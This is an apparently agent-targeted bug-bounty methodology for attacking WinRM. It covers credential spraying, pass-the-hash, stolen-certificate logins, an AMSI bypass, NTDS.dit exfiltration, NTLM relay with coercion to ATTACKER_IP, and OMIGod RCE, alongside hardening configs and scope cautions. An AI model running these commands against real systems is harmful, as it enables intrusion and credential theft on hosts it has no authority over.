---
technology: "WinRM / WS-Management"
kind: bug-bounty-methodology
audience: ai-agent
family: windows
version: 1.1
last-refresh: 2026-12-03
provenance: "evidence-grounded: 87 files / 918 command-context lines mined (evil-winrm invocations, 5985/5986 nmap signatures, winrm config commands, relay server setups). Upstream-verified: Microsoft WinRM installation/auth docs, about_Remote_Requirements, Hackplayers evil-winrm README (v4.x flags), WinRb winrm gem docs, adityatelange evil-winrm-py. 2026-11-12. Enriched 2026-12-03 toward the FastAPI methodology standard: added the WinRMS (5986) relay technique and its CbtHardeningLevel gate (SensePost/whiteflag 2025; default Relaxed verified against MS-WSMV ServiceAuthType), a verified current-year CVE table (HTTP.sys DoS CVE-2026-33096; evil-winrm download_dir traversal CVE-2026-55201; NTLM-reflection coercion context CVE-2025-33073), INSECURE/HARDENED service-config pairs, noise/scope (lockout + coercion blast-radius) discipline, CTF-vs-bounty notes, a falsifiable coverage closeout, and a References verification trail. No prior field knowledge removed; the Phase 4 relay framing was sharpened (plain 5985 is message-encrypted and generally not relayable — WinRMS 5986 is the viable relay target)."
ht-source:
  - "rewritten from HackTricks (src/network-services-pentesting/5985-5986-pentesting-omi.md), CC BY-NC 4.0, accessed 2026-11-13"
---

# WinRM bug bounty methodology

Target model: one SOAP endpoint per listener (5985 HTTP, 5986 HTTPS, both at
`/wsman`), auth at the HTTP layer (Negotiate/Kerberos by default), PowerShell
runspaces behind it. Authorization assumed throughout; every destructive step
has a non-destructive verify variant. Companion overview: [[winrm|WinRM]].

Password logins `-u/-p` dominate
(70 invocations), pass-the-hash `-H` next (41), Kerberos `-r`/tickets (24),
SSL `-S` (9), certificate auth `-c/-k` (2). The port is usually the last hop
of a chain, not the first finding.

## Triage table

| Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|
| Default-cred / sprayed login | valid password or hash + admin or Remote Management Users | n/a (credentialed) | PowerShell as user — Critical with admin |
| Pass-the-hash via Negotiate | NTHash + NTLM allowed (default) | n/a | Shell without plaintext — Critical |
| Basic auth over HTTP (5985) | admin enabled `Basic=true` + `AllowUnencrypted=true` | no | Cleartext creds on wire / login — High (finding on config alone) |
| Kerberos ticket auth | ticket + FQDN + realm | n/a | Shell under Kerberos-only policy (Protected Users) — Critical |
| Client-certificate auth | stolen PFX → cert/key pair, 5986 | n/a | Passwordless shell — Critical |
| NTLM relay to WinRM | coercion primitive + ntlmrelayx | yes (relay) | Shell as coerced SYSTEM/admin — Critical |
| OMI on 5985/5986 (Linux) | OMIGod CVE-2021-38647 (≤ OMI 1.6.8-1) | yes | Root RCE via one SOAP POST — Critical |
| Unauth enumeration | nmap -sV /wsman probe | yes | Service/version fingerprint — Info |

### Where the money is (ordering on a fresh target)

WinRM rarely *is* the vulnerability; it is the lever that converts something you already hold (a hash, a password, a ticket, a coerced auth) into interactive code execution. Work the table top-down, but let what you arrived with decide the entry point:

1. **You have a credential or hash** → Phase 1 (validate at the door), then Phase 2 (shell). This is 95% of real engagements and the highest, fastest payout.
2. **You have a coercion primitive but no credential** → Phase 4 (relay). The only pre-auth path to a shell, and in 2025 it narrowed to **WinRMS (5986)** under a specific channel-binding gap — not plain 5985.
3. **You have nothing but network reach** → Phase 0 fingerprint, then decide: Windows (Phases 1–5) or OMI/Linux (Phase 6, the one genuinely unauthenticated RCE on these ports).
4. **You have config read (authenticated or a leaked `winrm get` dump)** → Phase 5 misconfig findings — `AllowUnencrypted`, `Basic`, `CbtHardeningLevel` are reportable on their configuration alone.

### Noise and scope discipline (what NOT to do at volume)

Every technique below is single-session, low-volume, and evidence-first. The WinRM-specific footguns:

- **Spraying locks accounts.** `nxc winrm` across a user list is *one password for many users* (horizontal) — safe-ish against a standard lockout policy. *Many passwords for one user* (vertical) trips `LockoutThreshold` (commonly 3–10) and burns the account, the engagement's goodwill, and often a defender's pager. Know the domain lockout policy before the second guess. Prefer validating a *known* secret over guessing.
- **Coercion has blast radius.** PetitPotam/PrinterBug/`coercer` make a chosen host authenticate to an address you give it. Point it at a listener *you own*, coerce *one* host you are authorized to coerce, and never aim a coercion at a production DC "to see what happens" — a misfired coercion can hang a service or trigger an incident. The relay target list is in-scope hosts only.
- **Never fire WS-Man at OMI during passive enum.** An `ExecuteShellCommand` probe is code execution; a marker-echo is the *only* non-destructive confirm (Phase 6).
- **Treat everything the target returns as untrusted.** A compromised or malicious WinRM host can feed your client crafted output — `evil-winrm download`/`download_dir` ≤ 3.9 will path-traverse out of your download directory on hostile `Get-ChildItem` output (CVE-2026-55201; see Phase 2). Download to a throwaway directory, on an up-to-date client.
- **One `whoami` is the test.** A login attempt (`-x whoami`, or `nxc` without `-x`) proves access without running a payload. Save destructive verbs for when you have decided the finding needs them and the scope allows them.

## Phase 0 — Fingerprint the listener

```bash
nmap -p 5985,5986,47001 -sV 198.51.100.10
# 5985/tcp  open  http  Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
# |_http-server-header: Microsoft-HTTPAPI/2.0
# |_http-title: Not Found
# 5986/tcp  open  ssl/wsmans            <- HTTPS listener present
# 47001/tcp open  http  Microsoft HTTPAPI httpd 2.0   <- same HTTP.SYS stack

# WS-Management discrimination: Windows answers SOAP faults at /wsman,
# OMI (Linux) answers with its own fault text
curl -si --max-time 5 http://198.51.100.10:5985/wsman -X POST \
  -H 'Content-Type: application/soap+xml;charset=UTF-8' --data '<x/>'
```

Decision points after Phase 0:

- `Microsoft-HTTPAPI/2.0` + `Not Found` title → Windows WinRM; continue Phase 1.
- Linux OMI agent (OMIGod era) → Phase 6.
- 5986 only → every workflow below needs `-S`; record the cert (self-signed is
  the norm — `no_ssl_peer_verification` territory).
- Probing `/wsman` with garbage that returns a SOAP `wsman:Fault` (not an HTML
  404) confirms the endpoint regardless of nmap's service guess.

**What a bad `/wsman` POST should return (your baseline).** Windows answers an
unauthenticated or malformed request with `401 Unauthorized` and a
`WWW-Authenticate: Negotiate` (and, if enabled, `Kerberos`/`Basic`) header —
*this header line is a free auth-mode map before you send a single credential*:

```bash
curl -sI --max-time 5 http://198.51.100.10:5985/wsman -X POST \
  -H 'Content-Type: application/soap+xml;charset=UTF-8' --data '<x/>'
# HTTP/1.1 401
# Server: Microsoft-HTTPAPI/2.0
# WWW-Authenticate: Negotiate            <- Negotiate on (NTLM/Kerberos)
# WWW-Authenticate: Basic realm="WSMAN"  <- Basic ENABLED = Phase 5 finding candidate
```

A `WWW-Authenticate: Basic` line on 5985 is itself worth recording — it means
`Basic=true`, and if the body you then send over cleartext HTTP is accepted,
`AllowUnencrypted=true` too (Phase 5). **Evidence to capture at Phase 0:** the
nmap `-sV` line for 5985/5986/47001, the raw `401` headers (the
`WWW-Authenticate` set), and — for 5986 — the served certificate
(`openssl s_client -connect host:5986`) so you can note self-signed vs CA-issued.

## Phase 1 — Credential triage against the door

Validate recovered passwords/hashes at scale before touching evil-winrm
(non-destructive: a login attempt is the test; use `-x whoami` for one command,
no payload):

```bash
nxc winrm 198.51.100.10 -u user.list -p 'P@ssw0rd'        # spray, one pass
nxc winrm 198.51.100.10 -u administrator -H 31d6cfe0d16ae931b73c59d7e0c089c0  # PTH
# (Pwned!) marks admin-or-equivalent logins; (51x) marks valid-but-forbidden
```

Read the two outcomes differently: `(Pwned!)` = account may open a session
(Administrators / Remote Management Users); a status that authenticates but
denies = valid creds without the remoting right — pivot to other protocols
(SMB, MSSQL) with the same secrets. Observed pattern (repeatedly):
nxc winrm is the go/no-go gate before any interactive work.

**Precondition:** a candidate secret (password, NTHash, or a user list + one
password) that you are authorized to test, and knowledge of the domain lockout
policy if you are testing more than one password per account. **Decision point
after Phase 1:**

| nxc winrm output | Meaning | Next |
|---|---|---|
| `[+] domain\user:pass (Pwned!)` | Account is Administrators or Remote Management Users — session will open | Phase 2 (interactive shell) |
| `[+] ...` **without** `(Pwned!)` | Valid credential, but no remoting right | Pivot: same secret over SMB/MSSQL/LDAP; recheck after a privesc that adds the group |
| `[-] ...` | Auth failed | Wrong secret, or NTLM disabled (Protected Users) — try Kerberos (Phase 2) before discarding the secret |
| `STATUS_ACCOUNT_LOCKED_OUT` | You (or someone) tripped lockout | **Stop.** Note it, back off, do not continue spraying |

**Evidence to capture:** the exact `nxc winrm` line with the hash/password
redacted, the `(Pwned!)` / denied status verbatim, and the resolved
`domain\username`. That single line is the authorization proof the shell in
Phase 2 rests on — screenshot it before you open the session.

## Phase 2 — evil-winrm interactive workflows

Flag contract (upstream README v4.x — note `-a` is user-agent, NOT auth):

```bash
# password
evil-winrm -i 198.51.100.10 -u administrator -p 'P@ssw0rd'

# pass-the-hash (NTHash only; observed repeatedly)
evil-winrm -i 198.51.100.10 -u svc_backup -H 31d6cfe0d16ae931b73c59d7e0c089c0

# Kerberos (FQDN required; realm must exist in /etc/krb5.conf)
evil-winrm -i dc01.example.com -r EXAMPLE.COM -u user -p 'P@ssw0rd'
KRB5CCNAME=user.ccache evil-winrm -i dc01.example.com -r EXAMPLE.COM   # ccache
evil-winrm -i dc01.example.com -r EXAMPLE.COM -K ticket.kirbi          # kirbi/ccache file

# SSL + client certificate (extracted from a stolen PFX)
openssl pkcs12 -in stolen.pfx -nocerts -out private.key -nodes
openssl pkcs12 -in stolen.pfx -clcerts -nokeys -out cert.crt
evil-winrm -S -i dc01.example.com -c cert.crt -k private.key
```

Known client-side walls (observed, all with workarounds):

- **Kerberos AND SSL simultaneously** — stock ruby evil-winrm picks one
  transport; one observed estate patches `evil-winrm.rb` (ly4k patch: `transport:
  :kerberos` + `https://` endpoint + `no_ssl_peer_verification: true`) and
  runs `ruby evil-winrm-patched.rb -i dc01.example.com -S -r EXAMPLE.COM`.
  evil-winrm-py (`-k` = use Kerberos) is the packaged alternative.
- **OpenSSL 3.x kills NTLM** (MD4 retired): `Digest initialization failed` —
  enable the legacy provider in `openssl.cnf` (default+legacy sections
  activated) or `export OPENSSL_CONF=` a minimal conf enabling legacy.
- **Protected Users / NTLM-blocked targets**: use Kerberos only (`-r` + ticket).
- **Pivots**: wrap in `proxychains` (observed repeatedly)
  or run the raw script (`ruby /opt/evil-winrm/evil-winrm.rb ...`).

In-session toolkit (the reason evil-winrm beats plain pwsh here):

```text
*Evil-WinRM* PS> menu            # loads Invoke-Binary, Dll-Loader, Donut-Loader, Bypass-4MSI
*Evil-WinRM* PS> Bypass-4MSI     # dynamic AMSI bypass (observed)
*Evil-WinRM* PS> services        # per-service permission map, no admin needed
*Evil-WinRM* PS> upload /local/tool.exe C:\\Windows\\Temp\\t.exe
*Evil-WinRM* PS> download C:\\Windows\\NTDS\\ntds.dit   # observed: SAM/SYSTEM/ntds.dit pulled this way
```

`-s <dir>` preloads PowerShell scripts (type name = in-memory load;
observed: `-s .` then `adconnect.ps1` straight into the prompt; PowerView
uploads observed too). `-e <dir>` does the same for C#
assemblies (`Invoke-Binary` runs them in-process).

**Confirm the session, then capture three artifacts.** The decision point here
is binary — the prompt either returns `*Evil-WinRM* PS ...>` or it errors on the
transport (see the walls above). Once you have a prompt:

```text
*Evil-WinRM* PS> whoami                 # identity the session runs as
*Evil-WinRM* PS> whoami /groups         # confirms the Administrators / Remote Mgmt Users right
*Evil-WinRM* PS> hostname               # ties the shell to the authorized target
```

The evidence set for a login-chain finding is exactly: the client invocation
(hash redacted), the `Evil-WinRM shell vX.Y` banner, and one `whoami` — observed
engagements screenshot these three and nothing more.

**Client-side hygiene (the target is untrusted).** `evil-winrm` ≤ 3.9 has a
path-traversal in `download_dir()` (CVE-2026-55201, fixed 4.1): a malicious or
already-compromised host can return `Get-ChildItem` names containing `..\` that
the client joins unsanitised into your *local* filesystem, writing outside the
download directory. On any host you do not fully trust, run an up-to-date client
(≥ 4.1 — current release adds Ruby 4.0 support) and download into a throwaway
directory. Note too that `-a` is the **user-agent** flag, not auth — a recurring
misread that silently sends the default UA.

## Phase 3 — pwsh / Linux-native remoting (no extra tooling)

```bash
sudo apt install gss-ntlmssp powershell
pwsh
# client must trust the target when Kerberos can't run (workgroup/IP):
winrm quickconfig    # on a Windows attack box, or in pwsh: Enable-PSRemoting -Force
winrm set winrm/config/client '@{TrustedHosts="198.51.100.10"}'
$cred = Get-Credential example\\user
Enter-PSSession -ComputerName 198.51.100.10 -Credential $cred
```

Observed anchor: TrustedHosts is the error message you get before this
step. Linux pwsh + gss-ntlmssp gives NTLM remoting without evil-winrm —
useful when Ruby is unwanted on the host.

## Phase 4 — Relay into WinRM (no credentials at all)

WinRM is a prime relay *target* when signing is not enforced. ntlmrelayx
stands up both listeners itself:

```text
[*] Setting up WinRM (HTTP) Server on port 5985
[*] Setting up WinRMS (HTTPS) Server on port 5986
```

Pair with any coercion primitive (observed: `coercer coerce -l
ATTACKER_IP -t dc01.example.com ...`; NetExec coerce_plus reporting
`VULNERABLE, PetitPotam`) and catch SYSTEM-credential NTLM into a shell.
Non-destructive variant: relay to a listener you own that only logs (never
`-c` command execution) and report the captured authenticate event.

### 4.1 Which listener is actually relayable (sharpened 2025)

The two listeners are **not** equally exposed, and the common "relay to WinRM"
shorthand is misleading. Grounding (SensePost / whiteflag, 2025 — the authors
who wrote the impacket WinRM relay module, fortra/impacket PR 1947):

- **5985 (WinRM, HTTP) is generally NOT relayable.** The SOAP payload is
  message-encrypted with a key derived from the authenticating user's password
  (NTLM → RC4 session key; Kerberos → the ticket etype). A relayed session has
  no such key, so the body cannot be built. This is the *same* property that
  makes a "sniffable cleartext" claim false for Negotiate sessions on 5985.
- **5986 (WinRMS, HTTPS) IS the relay target** — the application data inside the
  TLS tunnel is *not* additionally message-encrypted, so TLS is the only
  protection, and TLS is defeated by relaying *through* the client. Whether the
  relay lands depends entirely on **channel binding (EPA/CBT)**.

The gate is the service's `CbtHardeningLevel` (element in
`winrm/config/service/auth`, verified against MS-WSMV ServiceAuthType —
**default is `Relaxed`**, and it only applies over HTTPS; over plain HTTP the
service ignores any CBT a client sends):

| `CbtHardeningLevel` | Behaviour | Relay to WinRMS? |
|---|---|---|
| `None` | Ignores channel binding entirely | **Yes** — unconditionally |
| `Relaxed` (**default**) | Uses CBT if the client sends it; accepts the request either way | **Yes, when the relayed client omits CBT** |
| `Strict` | Rejects any request that arrives without a valid CBT | No (for CBT-sending clients) |

So WinRMS is relayable when **any** of these holds: `CbtHardeningLevel=None`; or
the default `Relaxed` *and* the coerced/relayed client does not send a channel
binding token (a browser such as Firefox, or any non-CBT HTTP client); or the
authentication is **NTLMv1** (which supports neither signing nor CBT, so it is
always strippable — the condition under which the original PoC worked). The
sharp, counter-intuitive consequence: an admin who *removes* the plaintext 5985
listener and stands up 5986-only "for TLS" can **increase** relay exposure,
because 5985's payload encryption was doing the protecting and default-`Relaxed`
WinRMS is not. Record `CbtHardeningLevel` for any 5986 listener you can read.

```bash
# On a host you can authenticate to (or from a leaked config), read the gate:
winrm get winrm/config/service/auth          # look for CbtHardeningLevel = Relaxed/None/Strict
```

```text
# INSECURE — the default HTTPS posture that permits the relay
CbtHardeningLevel = Relaxed      # (or None) + 5986 reachable + NTLM permitted

# HARDENED — rejects CBT-less (i.e. relayed) authentications
winrm set winrm/config/service/auth '@{CbtHardeningLevel="Strict"}'
```

### 4.2 Running the relay (coercion → WinRMS shell)

```bash
# 1. Stand up the relay. ntlmrelayx hosts both WinRM servers; target the
#    in-scope host over HTTPS. Default action with no -c is an interactive shell.
ntlmrelayx.py -t https://dc01.example.com:5986/wsman -smb2support

# 2. Coerce ONE authorized host to authenticate to your listener (ATTACKER_IP).
coercer coerce -l ATTACKER_IP -t srv01.example.com -u user -p 'P@ssw0rd' -d example.com
#   or: petitpotam / printerbug against a single authorized target
```

The target string is the SOAP endpoint — `https://host:5986/wsman`. A successful
relay yields a shell as the coerced account (frequently a machine or SYSTEM
context). **Non-destructive variant for a bounty:** relay to a *logging-only*
listener you own (no `-c`, no `-i` interactive session) and report the captured
`NTLMSSP_AUTH` event plus the `CbtHardeningLevel=Relaxed/None` config — the
missing channel binding is the finding; you do not need to land the shell to
prove it.

**Coercion-to-SYSTEM context (2025).** Where the coercible host lacks SMB
signing, CVE-2025-33073 (NTLM reflection "one hop", patched June 2025) turns a
coerced authentication into SYSTEM on that host *without* a separate relay
target — WinRM then becomes the *post*-SYSTEM shell/pivot, not the relay sink.
It is SMB-to-SMB reflection, not a WinRM relay, so keep it out of the "relay to
WinRMS" claim — but it is the reason a coercion primitive alone is often enough
to reach a WinRM-reachable foothold on an unpatched estate.

**Evidence to capture:** the ntlmrelayx banner showing the WinRM/WinRMS servers,
the captured authenticate line (source host + account), the relay result
(`AdminStatus`/session or the logged auth), and the target's
`CbtHardeningLevel`. For the config-only finding, the `winrm get ...auth` dump
is sufficient on its own.

## Phase 5 — Server-side misconfig findings (no login required)

| Observation | Meaning |
|---|---|
| Basic accepted on 5985 | `AllowUnencrypted=true` + `Basic=true` — credentials in cleartext on any login (config finding) |
| 5986 with self-signed cert | common; downgrade-grade misconfig if 5985 also open with identical auth |
| 47001 + 5985 both open | default Windows posture, Info only |
| `CbtHardeningLevel=Relaxed`/`None` on a 5986 listener | WinRMS relayable (Phase 4.1) — High when a coercion path exists |
| Anonymous `/wsman` POST answered by non-Windows SOAP fault | OMI or third-party WS-Stack — fingerprint before assuming Windows |

These are findings you can make from a configuration read or an unauthenticated
header probe — no shell required. The two that stand on config alone:

```text
# INSECURE — cleartext credentials: Basic over unencrypted HTTP on 5985
AllowUnencrypted = true
Basic            = true          # a login here puts the password on the wire in base64

# HARDENED — service defaults (what a clean Windows host ships)
AllowUnencrypted = false
Basic            = false
Negotiate        = true          # NTLM/Kerberos only; message-encrypted on 5985
```

```text
# INSECURE — WinRMS that accepts relayed (CBT-less) authentications
CbtHardeningLevel = Relaxed      # default; also None

# HARDENED
CbtHardeningLevel = Strict       # rejects authentications without channel binding
```

Confirm `AllowUnencrypted`/`Basic` from the outside by sending a Basic
credential over HTTP and watching for a non-401 — the `WWW-Authenticate: Basic`
header from Phase 0 is the tell, and acceptance of the cleartext body confirms
`AllowUnencrypted=true`. Severity note: "Basic enabled" is a config finding on
its own; a *captured cleartext credential* on the wire is the High-severity
escalation of it, and only Basic/`AllowUnencrypted` makes that capture possible
— Negotiate sessions are message-encrypted even on 5985 (Reporting notes).

**Availability surface (not a config finding, current-year).** The whole
listener rides HTTP.SYS, so a kernel-level HTTP.sys flaw drops WinRM with it:
CVE-2026-33096 (April 2026, unauthenticated out-of-bounds read, CVSS 7.5) can
crash HTTP.sys and take down WinRM/IIS/47001 together. Patch-level, not a probe
you fire — never DoS a target to "confirm" it; cite the build.

## Phase 6 — OMIGod (CVE-2021-38647): 5985/5986 that is NOT Windows

The OMI agent (Azure Linux) exposed the same ports with an unauthenticated
SOAP endpoint: one `POST /wsman` with a crafted `ExecuteShellCommand` payload (operation on SCX_OperatingSystem)
returned command output in the response output stream (observed — raw requests POST to
`https://target:5986/wsman`, verify=False). Affected ≤ OMI 1.6.8-1, fixed
September 2021. Verify non-destructively by requesting a marker echo
(`id`-equivalent) and reading `StdOut`; never assume Windows because the port
says 5985.

OMI specifics (added 2026-11-13, rewritten from HackTricks; verified against
Microsoft's OMI advisory GHSA-fmh7-p6gp-8xpj and Wiz's OMIGOD research):

- **It is a different product.** Open Management Infrastructure is
  Microsoft's open-source DMTF CIM/WS-Management stack for Linux — deployed
  by Azure VM management extensions (Log Analytics, Diagnostics, Automation,
  Security Center/Configuration Management among them), usually without the
  tenant noticing. `omiengine` runs as root; Wiz also saw **1270/tcp** in
  some configurations.
- **The bug class is a missing-header default**: vulnerable builds authorize
  a request to `/wsman` *when the `Authorization` header is absent*. The RCE
  operation is `ExecuteShellCommand` against the
  `http://schemas.dmtf.org/wbem/wscim/1/cim-schema/2/SCX_OperatingSystem`
  class — the request body carries `<p:command>`/`<p:timeout>` inside the
  WS-Management SOAP envelope; a full working envelope needs the addressing
  fields from the public write-ups (Horizon3.ai ships a controlled-validation
  PoC). Note the exact operation name: it is `ExecuteShellCommand`, not the
  generic "ExecuteCommand" shorthand.
- **Version gate**: every OMI release below **1.6.8-1** is affected — the
  advisory covers CVE-2021-38647 (unauth RCE) plus three local
  privilege-escalation fixes (CVE-2021-38645, -38648, -38649) — **no
  workaround**, patch only. Distro backports make a bare package version
  weak evidence; confirm the deployed build.
- **Installation ≠ exposure**: OMI can run entirely over a local Unix socket
  with no network listener. Check what `omiengine` actually bound (and from
  which network position you sit) before reporting; a loopback-only listener
  can still matter when a lower-trust local service can be steered into
  proxying to it. Do not fire WS-Man requests during passive enumeration.

## Phase 7 — Known CVE quick table (verified)

WinRM's own protocol surface is small, so most of what matters on these ports is
either a *stack* bug (HTTP.SYS under the listener), a *different product* on the
same ports (OMI), or a *tooling* bug in the client you run. Weighted to
current-year advisories; older entries get one line of context only.

| Component | CVE | Problem | Fixed / gate |
|---|---|---|---|
| Windows HTTP.sys | CVE-2026-33096 | Unauthenticated out-of-bounds read crashes HTTP.sys → DoS of every listener on it (WinRM 5985/5986/47001, IIS). Patch-level, never a probe | Apr 2026 patch; CVSS 7.5 |
| evil-winrm (client) | CVE-2026-55201 | Path traversal in `download_dir()`: a malicious/compromised host returns `..\` in `Get-ChildItem` output and writes outside your download dir | 4.1 (use ≥ 4.1) |
| Windows (coercion ctx) | CVE-2025-33073 | NTLM reflection "one hop" → SYSTEM on hosts not enforcing SMB signing; SMB-to-SMB, *not* a WinRM relay — but the coercion-to-foothold primitive that precedes a WinRM shell | Jun 2025 patch |
| OMI (Linux, not WinRM) | CVE-2021-38647 | "OMIGod" unauthenticated RCE as root via `/wsman` with the `Authorization` header omitted; `ExecuteShellCommand` on `SCX_OperatingSystem` (Phase 6) | ≤ 1.6.8-1; patch only |
| powershell-mcp (tooling) | CVE-2026-137184 | WinRM username + plaintext password placed on the spawned PowerShell command line (local disclosure) — a client-hygiene note if you drive WinRM via this MCP | 0.5.3 |
| Nagios XI WinRM plugin | CVE-2025-34284 | Authenticated command injection in a *third-party* WinRM monitoring plugin — WinRM-adjacent, not the service | fixed 2024R2+ |

Reading the table: there is **no current-year unauthenticated RCE in the WinRM
service itself** — the pre-auth RCE on these ports is OMIGod, which is OMI, not
Windows. That absence is itself the point: on Windows, WinRM is a
credential/coercion-to-shell converter, and your findings come from *what feeds
it* (Phases 1–4) and *how it is configured* (Phase 5), not from a service-level
memory-corruption bug. Audit the *deployed* build, not a package guess — distro
backports (OMI) and stale tool installs (evil-winrm) both mislead a version
string.

## CTF vs. bug bounty — same door, different scoring

The mechanics are identical; what counts as a finding is not.

- **CTF:** WinRM is the *intended* path to the flag. A recovered hash or password
  (from a prior foothold) + `evil-winrm -i ... -H/-p` is the move; the box is
  built to let the Administrators/Remote Management Users login succeed. Expect
  the OpenSSL-3.x NTLM wall and the Kerberos+SSL wall (Phase 2) on hardened
  boxes — the lab *wants* you to apply the legacy-provider or ly4k workaround.
  Speed over evidence; no lockout policy to respect; no cleanup owed.
- **Bug bounty / authorized assessment:** a working login is only reportable if
  it represents a *security defect the program owns* — a sprayed default or
  reused credential, an over-privileged service account in Remote Management
  Users, Basic/`AllowUnencrypted` on the wire, or a relayable WinRMS listener.
  "I logged in with the credentials you gave me" is not a finding. Respect the
  lockout policy, keep the coercion blast radius to authorized hosts, frame
  config findings (Basic, CBT) on their own merits, and clean up (Reporting
  notes). The config-only findings (Phase 5) are frequently the *only*
  reportable WinRM items on a well-run estate.

## Reporting notes

- Evidence for a login chain: the exact client invocation (redacted hash),
  the shell banner (`Evil-WinRM shell v3.x`), one `whoami` output. Observed
  engagements consistently screenshot exactly these three.
- PTH severity anchor: no plaintext ever transmitted; NTLM-over-5985 sessions
  are message-encrypted (RC4 session key) — a sniffable-cleartext claim is
  only true for Basic/AllowUnencrypted combos.
- Cleanup: exit sessions, delete uploaded tools (`upload`ed files listed in
  the transcript), remove any staged cert/key material.

## Coverage closeout — falsifiable claims

Know when you are done and be able to defend it. Frame coverage as claims you
actively tried to *disprove*: a claim you attacked and could not break is
evidence; a ticked checklist is not. For each, record the method, the exact
request/output, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A recovered credential/hash opens a session | every candidate returns `[-]` or a no-`(Pwned!)` deny on `nxc winrm` (Phase 1) |
| The listener accepts cleartext credentials | no `WWW-Authenticate: Basic` on 5985, or a Basic login over HTTP is rejected (`AllowUnencrypted=false`) (Phase 0, 5) |
| An NTLM hash alone yields a shell | PTH `-H` is refused — NTLM disabled (Protected Users / `Negotiate` gated to Kerberos) (Phase 2) |
| A coerced auth can be relayed to WinRMS | 5986 absent, or `CbtHardeningLevel=Strict`, or clients send CBT / only NTLMv2 negotiated (Phase 4.1) |
| The port is Windows WinRM (not OMI) | `/wsman` returns a Windows SOAP fault + `Microsoft-HTTPAPI/2.0`; a marker-echo via `ExecuteShellCommand` does **not** return output (Phase 6) |
| A valid login carries a remoting right the program did not intend | the authenticating account is only in Administrators/Remote Mgmt Users by design, not via an over-broad service/tooling grant |

The claims you can rarely close from outside: whether `AllowUnencrypted`/`Basic`
or `CbtHardeningLevel` are set as shown (you see the *effect*, not always the
stored value) and the deployed OMI/HTTP.sys patch build. Name those as
configuration/patch requirements on the customer, not as proven properties of
the host, unless you read the config directly.

## Appendix A — Tool map

- **evil-winrm** (ruby, LGPL-3.0, Hackplayers) — primary interactive client;
  PTH, Kerberos, certs, AMSI bypass, file transfer. Phases 2.
- **evil-winrm-py** (python/pypsrp, MIT) — `-k` Kerberos incl. ticket auth;
  use when ruby+SSL+Kerberos collide. Phase 2.
- **NetExec / CrackMapExec** (`winrm` protocol) — spray, PTH, `-x` exec. Phase 1.
- **impacket ntlmrelayx** — WinRM/WinRMS relay servers. Phase 4.
- **coercer / PetitPotam / NetExec coerce_plus** — authentication coercion to
  feed the relay. Phase 4.
- **nmap / curl** — listener fingerprinting and stack discrimination. Phase 0.
- **OpenSSL** — PFX splitting for cert auth; legacy-provider workaround. Phase 2.

## Appendix B — Quick reference

```bash
nmap -p 5985,5986,47001 -sV 198.51.100.10                  # listener map
nxc winrm 198.51.100.10 -u users -p 'P@ssw0rd'             # spray gate
evil-winrm -i 198.51.100.10 -u svc -H <NTHASH>             # pass-the-hash
evil-winrm -i dc01.example.com -r EXAMPLE.COM -K user.ccache  # kerberos ticket
evil-winrm -S -i dc01.example.com -c cert.crt -k private.key  # cert auth (5986)
ruby evil-winrm-patched.rb -i dc01.example.com -S -r EXAMPLE.COM  # kerb+ssl patch
```

Auth-defaults crib (service side, upstream Microsoft docs): Negotiate=true,
Kerberos=true, Basic=false, Certificate=false, CredSSP=false,
AllowUnencrypted=false; ports HTTP 5985 / HTTPS 5986 (WinRM 2.0+),
compat listeners 80/443 possible; access = Administrators + Remote
Management Users only.

## References

Primary sources consulted for the 2026-12-03 enrichment (version gates,
defaults, and technique claims are grounded here; placeholders are RFC 5737 /
example.com throughout):

- Microsoft, *Authentication for Remote Connections* (WinRM auth modes, defaults) — https://learn.microsoft.com/windows/win32/winrm/authentication-for-remote-connections
- Microsoft, MS-WSMV §2.2.4.34 *ServiceAuthType* (`CbtHardeningLevel` default = Relaxed; HTTPS-only applicability) — https://learn.microsoft.com/openspecs/windows_protocols/ms-wsmv/e4e963f4-cae9-4821-9efa-65e8f839a30b
- Microsoft, Group Policy *Specify channel binding token hardening level* (Strict/Relaxed/None semantics) — https://learn.microsoft.com/windows/client-management/mdm/policy-csp-remotemanagement
- SensePost / whiteflag, *Is TLS more secure? The WinRMS case* (5985 message-encrypted ⇒ not relayable; 5986 relayable under CBT=None/Relaxed-no-CBT/NTLMv1; impacket WinRM module, fortra PR 1947), 2025 — https://sensepost.com/blog/2025/is-tls-more-secure-the-winrms-case./
- Praetorian, *CVE-2025-33073: NTLM reflection, one hop* (SMB-to-SMB reflection → SYSTEM on hosts without SMB signing; June 2025 patch; coercion context) — https://www.praetorian.com/blog/cve-2025-33073-ntlm-reflection-one-hop
- NVD, CVE-2026-33096 (Windows HTTP.sys unauthenticated DoS; affects WinRM/IIS listeners on HTTP.SYS) — https://nvd.nist.gov/vuln/detail/CVE-2026-33096
- NVD, CVE-2026-55201 (evil-winrm `download_dir()` path traversal ≤ 3.9; fixed 4.1) — https://nvd.nist.gov/vuln/detail/CVE-2026-55201
- Snyk, *Directory Traversal in evil-winrm < 4.1* (fix commit; `File.basename()` sanitisation) — https://security.snyk.io/vuln/SNYK-RUBY-EVILWINRM-17661041
- Microsoft OMI advisory GHSA-fmh7-p6gp-8xpj (CVE-2021-38647 "OMIGod" + siblings; ≤ 1.6.8-1, no workaround) — https://github.com/advisories/GHSA-fmh7-p6gp-8xpj
- Hackplayers, *evil-winrm* README / CHANGELOG (v4.x flag contract: `-H`/`-r`/`-c`/`-k`/`-S`, `-a` = user-agent; 4.1 release) — https://github.com/Hackplayers/evil-winrm
- adityatelange/evil-winrm-py (Kali package; `-k` Kerberos, `--cert-pem`/`--priv-key-pem`) — https://www.kali.org/tools/evil-winrm-py/

Facts carried from the prior version (evidence-grounded corpus mining + the
2026-11-12 upstream verification, and the HackTricks-derived OMI material) retain
their original provenance in the frontmatter and in Phase 6; nothing from that
body was removed in this enrichment.
